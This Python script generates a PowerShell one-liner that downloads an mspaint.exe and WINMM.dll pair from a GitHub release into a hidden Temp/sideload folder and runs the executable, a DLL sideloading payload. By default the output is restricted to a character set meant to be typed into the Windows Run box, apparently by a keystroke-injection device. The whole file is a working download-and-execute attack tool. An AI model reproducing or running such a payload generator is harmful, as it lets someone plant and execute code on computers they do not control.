#!/usr/bin/env python3
# gen_payload.py - generate the Windows payload that downloads the
# mspaint.exe + WINMM.dll pair from the GitHub release and runs mspaint.
#
# Default output uses only the pcrecover HID-safe character set
# (no $ or backslash), so it can be typed into the Run box directly.
# Usage:
#   python3 gen_payload.py            # HID-safe line for the Run box
#   python3 gen_payload.py --raw      # PowerShell with $env:LOCALAPPDATA
import argparse

TAG = "65ddea"
REPO = "Windows81/WINMM-Bridge"
ASSETS = ("mspaint.exe", "WINMM.dll")
DEST_EXPR = "([Environment]::GetFolderPath('LocalApplicationData') + '/Temp/sideload')"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--tag", default=TAG)
    ap.add_argument("--raw", action="store_true")
    a = ap.parse_args()

    base = f"https://github.com/{REPO}/releases/download/{a.tag}"

    if a.raw:
        d = "$env:LOCALAPPDATA + '/Temp/sideload'"
        parts = [
            f"$d = {d}", "New-Item -ItemType Directory -Force -Path $d | Out-Null",
            *(
                f"(New-Object Net.WebClient).DownloadFile('{base}/{name}', ($d + '/{name}'))"
                for name in ASSETS
            ),
            "Start-Process ($d + '/mspaint.exe')",
        ]
    else:
        parts = [
            f"New-Item -ItemType Directory -Force -Path {DEST_EXPR} | Out-Null",
            *(
                f"(New-Object Net.WebClient).DownloadFile('{base}/{name}', ({DEST_EXPR} + '/{name}'))"
                for name in ASSETS
            ),
            f"Start-Process ({DEST_EXPR} + '/mspaint.exe')",
        ]

    print("; ".join(parts))
    return parts


if __name__ == "__main__":
    main()
